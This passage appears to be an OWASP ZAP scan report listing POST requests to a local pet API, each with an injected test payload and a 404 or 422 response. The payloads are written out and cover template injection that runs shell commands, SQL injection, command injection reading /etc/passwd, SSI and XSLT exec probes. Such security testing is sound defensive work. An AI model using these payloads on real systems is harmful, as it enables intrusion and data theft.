* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("zj 1216*1191 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("zj#set($x=4987*5009)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("zj#{6796*4954}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("zj${9274*6178}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("zj<%=9862*8716%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("zj<p th:text=\"${8894*2371}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("zj{#3053*5072}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("zj{5703*7753}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("zj{@5630*6696}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("zj{@math key=\"4924\" method=\"multiply\" operand=\"8628\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("zj{{69250|add:42900}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("zj{{7008*1767}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("zj{{=4848*9748}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("zj{{print \"6376\" \"3126\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/
  * Node Name: `http://host.docker.internal:3299/api/pets/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("5;URL='https://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("5;URL='https://8225419074784479462.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("Set-cookie: Tamper=36d25e8f-19ed-4c24-97d0-437fc5f425b1")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("URL='http://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("YvrtlRLxkcfgosomGgvkeOHvQffAFZiOttvmuSuSRnOLPvorMlQVUoygspaQaTaUtBNMjojhprNnAIsAQuGomcBBBVpQRiJRUYDuVaCNSgraGrFoRhVrXEfinhltcTrenKaCHydParAVcSrLdTfUeTgxTdyAVxTsYOtNcMsqTetiTUqylSMroOEoOjadMXGcaenoGuwrSpEiNPQhxFhDxZhFOTvkPMCxXXrnTfKFXKwtwbWXRPdwLkqeimfJapxYnwbStMxVKErPBnEdLyeYXpFSVSadMKfQcQMpkRIZOWQYidAmCDeWdhAoFyZpjArELUpYLijufGxhcbfAsLkQkRpaAIVaxZMSUfbCJVcuddMKvgOgcjBWlJaqcyqNYEALLOedMEdTtWLChAaObJmUqeXipOTUieyWpEvUvihBWYTBMkwAbvYsttfoFonhoJspAIQSBRWZUVoXBlcBhJvIjlXDhUcxNsvDexxHICOLiGHUDECYCkXAIocqfXSFbGc)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("\"+response.write(705,196*920,305)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
